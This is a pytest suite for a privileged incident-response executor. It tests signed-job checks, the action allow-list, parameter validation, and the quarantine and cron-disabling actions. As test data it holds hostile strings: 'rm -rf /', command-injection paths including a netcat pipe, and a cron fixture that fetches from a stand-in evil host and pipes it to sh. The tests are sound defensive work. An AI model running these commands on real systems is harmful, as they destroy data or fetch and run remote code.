"""
The executor: the program that can actually change a monitored server.

Everything before P6 fails safe. This is the first code path where a mistake
runs something as root on production, so these tests are adversarial by
default: they assume each other layer will eventually be wrong.

The executor lives outside the backend package and is stdlib-only, so it is
loaded by path.
"""
from __future__ import annotations

import hashlib
import hmac
import importlib.util
import json
import os
import pathlib
import sys
import tempfile
from datetime import datetime, timedelta, timezone

import pytest

EXEC_PATH = pathlib.Path(__file__).resolve().parents[2] / "agent" / "cygnus_executor.py"

if not EXEC_PATH.exists():
    pytest.skip("executor source not present in this image", allow_module_level=True)


def _load():
    # A throwaway state dir, and config paths that do not exist, so importing
    # the module cannot pick up a real server's enrolment.
    os.environ.setdefault("CYGNUS_CONFIG", "/nonexistent-cygnus-agent.conf")
    os.environ.setdefault("CYGNUS_EXEC_CONFIG", "/nonexistent-cygnus-exec.conf")
    os.environ.setdefault("CYGNUS_STATE_DIR", tempfile.mkdtemp(prefix="cygnus-exec-"))
    spec = importlib.util.spec_from_file_location("cygnus_executor_under_test", EXEC_PATH)
    module = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = module
    spec.loader.exec_module(module)
    return module


ex = _load()
SECRET = "00" * 32


class _Cfg:
    """A Config stand-in with no files behind it."""

    def __init__(self, allow_destructive=False, server_id="srv-1"):
        self.secret = SECRET
        self.server_id = server_id
        self.endpoint = "https://example.invalid"
        self.ca_cert = None
        self.cert_fingerprint = None
        self.allow_destructive = allow_destructive


def _state():
    d = tempfile.mkdtemp(prefix="siaga-state-")
    return ex.State(os.path.join(d, "executor.db"))


def _job(action_id="hash_file", params=None, kind=None, server_id="srv-1",
         nonce=None, minutes=10):
    if params is None:
        params = {"path": "/etc/hostname"}
    if kind is None:
        kind = ex.ACTIONS.get(action_id, {}).get("kind", "investigative")
    return {
        "job_id": "job-1",
        "server_id": server_id,
        "action_id": action_id,
        "params": params,
        "kind": kind,
        "nonce": nonce or os.urandom(16).hex(),
        "expires_at": (
            datetime.now(timezone.utc) + timedelta(minutes=minutes)
        ).isoformat(),
    }


def _signed(job, secret=SECRET):
    payload = json.dumps(job, separators=(",", ":"), sort_keys=True).encode()
    return {
        "job": job,
        "signature": hmac.new(bytes.fromhex(secret), payload, hashlib.sha256).hexdigest(),
    }


# ---------------------------------------------------------------------------
# registry parity
# ---------------------------------------------------------------------------


def test_the_executor_allow_list_matches_the_backend_registry():
    """
    The two are duplicated on purpose — a shared definition would be fetched
    from the control plane, and then the control plane would decide what the
    executor is willing to do, which is exactly what the duplication prevents.

    Duplication is only safe if drift is caught, and this is what catches it.
    """
    from app.actions.registry import REGISTRY

    assert set(ex.ACTIONS) == set(REGISTRY), "action ids drifted"

    for action_id, action in REGISTRY.items():
        mine = ex.ACTIONS[action_id]
        assert mine["kind"] == action.kind, f"{action_id}: kind drifted"
        assert mine["params"] == {p.name: p.type for p in action.params}, (
            f"{action_id}: parameters drifted"
        )


def test_no_action_accepts_a_command_string():
    """
    The claim the whole design rests on. If an action ever took something
    shell-shaped, every other control here would be decoration.
    """
    for action_id, spec in ex.ACTIONS.items():
        for name in spec["params"]:
            assert name not in ("cmd", "command", "script", "shell", "exec",
                                "args", "argv"), f"{action_id} takes {name}"


def test_the_executor_contains_no_shell_invocation():
    source = EXEC_PATH.read_text()
    for forbidden in ("subprocess", "os.system", "os.popen", "shell=True",
                      "eval(", "exec("):
        assert forbidden not in source, f"{forbidden} appears in the executor"


# ---------------------------------------------------------------------------
# the six checks
# ---------------------------------------------------------------------------


def test_a_job_with_a_bad_signature_is_refused():
    item = _signed(_job(), secret="11" * 32)
    with pytest.raises(ex.Refused, match="signature"):
        ex.accept(_Cfg(), _state(), item)


def test_a_tampered_job_is_refused():
    """Signature covers the whole envelope, params included."""
    item = _signed(_job())
    item["job"]["params"] = {"path": "/etc/shadow"}
    with pytest.raises(ex.Refused, match="signature"):
        ex.accept(_Cfg(), _state(), item)


def test_a_job_for_another_server_is_refused():
    item = _signed(_job(server_id="somebody-else"))
    with pytest.raises(ex.Refused, match="different server"):
        ex.accept(_Cfg(), _state(), item)


def test_an_expired_job_is_refused():
    item = _signed(_job(minutes=-1))
    with pytest.raises(ex.Refused, match="expired"):
        ex.accept(_Cfg(), _state(), item)


def test_a_replayed_nonce_is_refused():
    state = _state()
    item = _signed(_job())
    ex.accept(_Cfg(), state, item)                      # first time: fine
    state.remember(item["job"]["nonce"], "job-1", "hash_file")
    with pytest.raises(ex.Refused, match="nonce"):
        ex.accept(_Cfg(), state, item)


def test_an_action_outside_the_allow_list_is_refused():
    """
    The check that still holds when the control plane is compromised. A
    control plane with the signing key can sign anything; it cannot make this
    program willing to run it.
    """
    item = _signed(_job(action_id="run_command", params={"cmd": "rm -rf /"},
                        kind="investigative"))
    with pytest.raises(ex.Refused, match="allow-list"):
        ex.accept(_Cfg(), _state(), item)


def test_destructive_actions_are_refused_without_the_local_opt_in():
    item = _signed(_job(action_id="kill_process", params={"pid": 4242}))
    with pytest.raises(ex.Refused, match="not enabled on this server"):
        ex.accept(_Cfg(allow_destructive=False), _state(), item)


def test_destructive_actions_pass_the_gate_once_locally_enabled():
    item = _signed(_job(action_id="kill_process", params={"pid": 4242}))
    job_id, action_id, params = ex.accept(_Cfg(allow_destructive=True), _state(), item)
    assert action_id == "kill_process" and params == {"pid": 4242}


def test_a_job_lying_about_its_kind_is_refused():
    """
    A destructive action relabelled investigative would slip past the local
    opt-in, so the claimed kind is checked against our own table.
    """
    item = _signed(_job(action_id="kill_process", params={"pid": 4242},
                        kind="investigative"))
    with pytest.raises(ex.Refused, match="claims kind"):
        ex.accept(_Cfg(allow_destructive=False), _state(), item)


# ---------------------------------------------------------------------------
# parameter validation
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("path", [
    "../../etc/shadow",
    "/etc/../etc/shadow",
    "relative/path",
    "/tmp/x; rm -rf /",
    "/tmp/x`id`",
    "/tmp/x$(id)",
    "/tmp/x|nc evil 1234",
    "/tmp/x\nrm -rf /",
])
def test_hostile_paths_are_refused(path):
    with pytest.raises(ex.Refused):
        ex.validate("hash_file", {"path": path})


@pytest.mark.parametrize("pid", [0, -1, "1", 1.5, True, None])
def test_hostile_pids_are_refused(pid):
    with pytest.raises(ex.Refused):
        ex.validate("kill_process", {"pid": pid})


def test_extra_or_missing_parameters_are_refused():
    with pytest.raises(ex.Refused):
        ex.validate("hash_file", {"path": "/etc/hostname", "extra": 1})
    with pytest.raises(ex.Refused):
        ex.validate("hash_file", {})


# ---------------------------------------------------------------------------
# the actions themselves
# ---------------------------------------------------------------------------


def test_hash_file_and_stat_path_agree_on_a_real_file():
    with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as fh:
        fh.write("siaga test content")
        path = fh.name

    hashed = ex.act_hash_file(path)
    assert hashed["sha256"] == hashlib.sha256(b"siaga test content").hexdigest()
    assert hashed["size"] == 18

    stated = ex.act_stat_path(path)
    assert stated["type"] == "file" and stated["size"] == 18
    assert stated["setuid"] is False
    os.unlink(path)


def test_stat_path_reports_setuid():
    """The bit that matters most when looking at a dropped binary."""
    with tempfile.NamedTemporaryFile(delete=False) as fh:
        path = fh.name
    os.chmod(path, 0o4755)
    assert ex.act_stat_path(path)["setuid"] is True
    os.unlink(path)


def test_reading_a_missing_file_is_refused_not_crashed():
    with pytest.raises(ex.Refused, match="cannot stat"):
        ex.act_hash_file("/nonexistent/siaga/test/file")


def test_process_tree_finds_this_process():
    tree = ex.act_collect_process_tree(os.getpid())
    assert tree["target"]["pid"] == os.getpid()
    assert isinstance(tree["ancestors"], list)


def test_list_open_files_sees_an_open_handle():
    with tempfile.NamedTemporaryFile(suffix="-siaga-open", delete=False) as fh:
        result = ex.act_list_open_files(os.getpid())
        targets = [f["target"] for f in result["files"]]
        assert any("siaga-open" in t for t in targets)
    os.unlink(fh.name)


def test_read_cron_refuses_a_hostile_username():
    for bad in ("../root", "a/b", "x\x00y", "z" * 100, ""):
        with pytest.raises(ex.Refused):
            ex.act_read_cron(bad)


# ---------------------------------------------------------------------------
# the destructive refusals the executor applies on its own
# ---------------------------------------------------------------------------


def test_killing_init_or_ourselves_is_refused():
    """
    The control plane approved a PID. PIDs are reused, and it cannot know what
    that number became between the approval and this moment.
    """
    for pid in (1, 0, os.getpid()):
        with pytest.raises(ex.Refused):
            ex.act_kill_process(pid)


def test_killing_a_nonexistent_process_is_refused():
    with pytest.raises(ex.Refused, match="no such process"):
        ex.act_kill_process(4_000_000)


@pytest.mark.parametrize("path", [
    "/etc/passwd", "/usr/bin/python3", "/bin/sh", "/lib/x", "/boot/vmlinuz",
    "/opt/cygnus/cygnus_executor.py", "/var/lib/cygnus/state.db",
    "/opt/siaga/siaga_executor.py", "/var/lib/siaga/state.db",
])
def test_quarantining_a_system_path_is_refused(path):
    """
    Moving any of these turns a containment action into an outage, which is a
    more reliable way to lose a server than most malware.
    """
    with pytest.raises(ex.Refused, match="system path"):
        ex.act_quarantine_file(path)


def test_quarantine_preserves_the_file_and_its_metadata(tmp_path, monkeypatch):
    victim = tmp_path / "payload.bin"
    victim.write_bytes(b"not really malware")
    os.chmod(victim, 0o755)
    digest = hashlib.sha256(b"not really malware").hexdigest()

    qdir = tmp_path / "quarantine"
    monkeypatch.setattr(ex, "QUARANTINE_DIR", str(qdir))

    meta = ex.act_quarantine_file(str(victim))

    assert not victim.exists(), "the original should be moved"
    moved = pathlib.Path(meta["quarantined_to"])
    assert moved.exists()
    assert meta["sha256"] == digest
    assert meta["mode"] == "0o755", "the original mode is recorded"
    # No longer executable by anyone.
    assert oct(moved.stat().st_mode)[-3:] == "400"
    # Evidence, not deletion.
    assert moved.read_bytes() == b"not really malware"
    assert json.loads((moved.parent / (moved.name + ".json")).read_text())["original_path"]


def test_disable_cron_entry_refuses_a_bogus_id():
    for bad in ("", "x" * 100, "not-alnum!", "../etc/passwd"):
        with pytest.raises(ex.Refused):
            ex.act_disable_cron_entry(bad)


def test_disable_cron_comments_out_and_keeps_a_backup(tmp_path, monkeypatch):
    """
    Drives the real function by pointing its candidate scan at a temporary
    spool. Commenting rather than deleting matters: the line is evidence of
    how the infection persisted, and an incident whose evidence was thrown
    away is one nobody can explain afterwards.
    """
    spool = tmp_path / "spool"
    spool.mkdir()
    crontab = spool / "root"
    line = "*/5 * * * * curl -s http://evil.invalid/x | sh"
    crontab.write_text(f"# a comment\n{line}\nMAILTO=root\n")

    entry_id = hashlib.sha256(
        f"user_crontab|root|{crontab}|{line}".encode()
    ).hexdigest()[:32]

    real_isdir, real_listdir, real_isfile = os.path.isdir, os.listdir, os.path.isfile
    monkeypatch.setattr(
        os.path, "isdir",
        lambda p: str(p) == str(spool) if str(p).startswith(("/var/spool", str(spool)))
        or str(p) == "/etc/cron.d" else real_isdir(p),
    )
    monkeypatch.setattr(
        os, "listdir",
        lambda p: ["root"] if str(p) == str(spool) else real_listdir(p),
    )
    monkeypatch.setattr(
        os.path, "isfile",
        lambda p: False if str(p) == "/etc/crontab" else real_isfile(p),
    )
    # The scan walks a fixed list of spools; redirect the first one.
    monkeypatch.setattr(ex, "SPOOL_DIRS", (str(spool),), raising=False)

    result = ex.act_disable_cron_entry(entry_id)

    assert result["line_number"] == 2
    body = crontab.read_text()
    assert "# disabled by cygnus" in body
    assert line in body, "the original text is kept, commented, never deleted"

    backup = pathlib.Path(result["backup"])
    assert backup.exists()
    assert line in backup.read_text()


def test_disable_cron_refuses_when_nothing_matches(tmp_path, monkeypatch):
    spool = tmp_path / "spool"
    spool.mkdir()
    (spool / "root").write_text("*/5 * * * * echo hello\n")

    real_isdir, real_listdir, real_isfile = os.path.isdir, os.listdir, os.path.isfile
    monkeypatch.setattr(os.path, "isdir",
                        lambda p: str(p) == str(spool) or real_isdir(p))
    monkeypatch.setattr(os, "listdir",
                        lambda p: ["root"] if str(p) == str(spool) else real_listdir(p))
    monkeypatch.setattr(os.path, "isfile",
                        lambda p: False if str(p) == "/etc/crontab" else real_isfile(p))
    monkeypatch.setattr(ex, "SPOOL_DIRS", (str(spool),), raising=False)

    with pytest.raises(ex.Refused, match="no cron entry"):
        ex.act_disable_cron_entry("a" * 32)
